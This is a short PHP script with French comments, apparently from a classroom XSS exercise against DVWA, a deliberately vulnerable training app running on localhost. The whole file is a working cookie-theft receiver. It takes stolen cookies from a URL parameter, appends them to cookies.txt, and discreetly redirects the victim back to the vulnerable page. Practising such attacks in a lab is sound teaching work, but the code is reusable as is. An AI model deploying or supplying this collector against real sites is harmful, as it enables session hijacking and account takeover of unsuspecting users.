<?php
// Script de vol de cookie (TP2 - XSS)
$cookie = $_GET['c'];
$file = 'cookies.txt';
file_put_contents($file, $cookie . "\n", FILE_APPEND);
// Redirection discrète
header('Location: http://localhost/dvwa/vulnerabilities/xss_r/');
exit();
?>